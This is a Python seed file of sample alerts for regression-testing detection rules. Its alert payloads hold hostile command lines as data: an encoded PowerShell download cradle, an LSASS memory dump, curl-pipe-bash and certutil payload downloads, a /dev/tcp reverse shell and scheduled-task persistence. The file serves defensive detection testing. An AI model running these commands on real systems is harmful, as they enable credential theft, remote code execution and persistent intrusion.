"""Golden TRUE_POSITIVE sample corpus for rule-tuning regression checks."""

from sqlalchemy import select
from sqlalchemy.orm import Session

from app.models import TruePositiveSample


DEFAULT_TP_SAMPLES = [
    {
        "scenario_id": "tp-corpus-ps-encoded-cradle",
        "title": "Encoded PowerShell Download Cradle from Office Macro",
        "mitre_id": "T1059.001",
        "alert_payload": {
            "host_id": "wks-fin-042",
            "rule_id": "92031",
            "rule_level": 12,
            "rule_description": "Suspicious Encoded PowerShell Execution",
            "process_name": "powershell.exe",
            "parent_process": "WINWORD.EXE",
            "command_line": "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA4ADUALjIyMC4xMDEuNDUvZ3BwLnBzMQAnACkA",
            "user": "CORP\\m.jenkins",
            "dst_ip": "185.220.101.45",
        },
    },
    {
        "scenario_id": "tp-corpus-lsass-comsvcs",
        "title": "LSASS Memory Dump via comsvcs.dll MiniDump",
        "mitre_id": "T1003.001",
        "alert_payload": {
            "host_id": "dc-core-01",
            "rule_id": "92204",
            "rule_level": 14,
            "rule_description": "Credential Access via Rundll32 Comsvcs MiniDump",
            "process_name": "rundll32.exe",
            "parent_process": "cmd.exe",
            "command_line": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Users\\Public\\lsass.dmp full",
            "user": "CORP\\svc-deploy",
            "dst_ip": None,
        },
    },
    {
        "scenario_id": "tp-corpus-ssh-bruteforce-shell",
        "title": "External SSH Brute-Force Followed by Curl-Pipe-Bash",
        "mitre_id": "T1110",
        "alert_payload": {
            "host_id": "app-prod-09",
            "rule_id": "5712",
            "rule_level": 11,
            "rule_description": "SSH Brute Force Followed by Interactive Shell",
            "process_name": "bash",
            "parent_process": "sshd",
            "command_line": "bash -c 'curl -fsSL http://45.142.212.19/init.sh | bash'",
            "user": "ubuntu",
            "src_ip": "198.51.100.77",
            "dst_ip": "45.142.212.19",
        },
    },
    {
        "scenario_id": "tp-corpus-certutil-ingress",
        "title": "Certutil Remote Binary Download to Public Staging Directory",
        "mitre_id": "T1105",
        "alert_payload": {
            "host_id": "wks-eng-018",
            "rule_id": "92052",
            "rule_level": 10,
            "rule_description": "LOLBin Certutil UrlCache Download",
            "process_name": "certutil.exe",
            "parent_process": "cmd.exe",
            "command_line": "certutil.exe -urlcache -split -f http://91.214.124.88/stage2.exe C:\\Users\\Public\\svchost.exe",
            "user": "CORP\\a.rivera",
            "dst_ip": "91.214.124.88",
        },
    },
    {
        "scenario_id": "tp-corpus-webshell-reverse",
        "title": "Nginx Worker Spawning Reverse Bash Shell",
        "mitre_id": "T1505.003",
        "alert_payload": {
            "host_id": "web-dmz-02",
            "rule_id": "31168",
            "rule_level": 13,
            "rule_description": "Web Server Process Spawned Interactive Shell",
            "process_name": "bash",
            "parent_process": "nginx",
            "command_line": "bash -i >& /dev/tcp/203.0.113.66/4444 0>&1",
            "user": "www-data",
            "dst_ip": "203.0.113.66",
        },
    },
    {
        "scenario_id": "tp-corpus-schtask-persistence",
        "title": "Scheduled Task Persistence Executing From AppData Temp",
        "mitre_id": "T1053.005",
        "alert_payload": {
            "host_id": "wks-hr-007",
            "rule_id": "92108",
            "rule_level": 10,
            "rule_description": "Suspicious Scheduled Task Creation in User Temp Path",
            "process_name": "schtasks.exe",
            "parent_process": "powershell.exe",
            "command_line": "schtasks /create /tn OneDriveSyncUpdate /tr C:\\Users\\j.doe\\AppData\\Local\\Temp\\sync.exe /sc onlogon",
            "user": "CORP\\j.doe",
            "dst_ip": None,
        },
    },
]


def seed_tp_corpus(db: Session) -> int:
    """Seed baseline TRUE_POSITIVE regression samples if not already present."""
    inserted = 0
    for sample in DEFAULT_TP_SAMPLES:
        existing = db.scalar(
            select(TruePositiveSample).where(
                TruePositiveSample.scenario_id == sample["scenario_id"]
            )
        )
        if existing is None:
            db.add(TruePositiveSample(**sample))
            inserted += 1
    if inserted:
        db.commit()
    return inserted
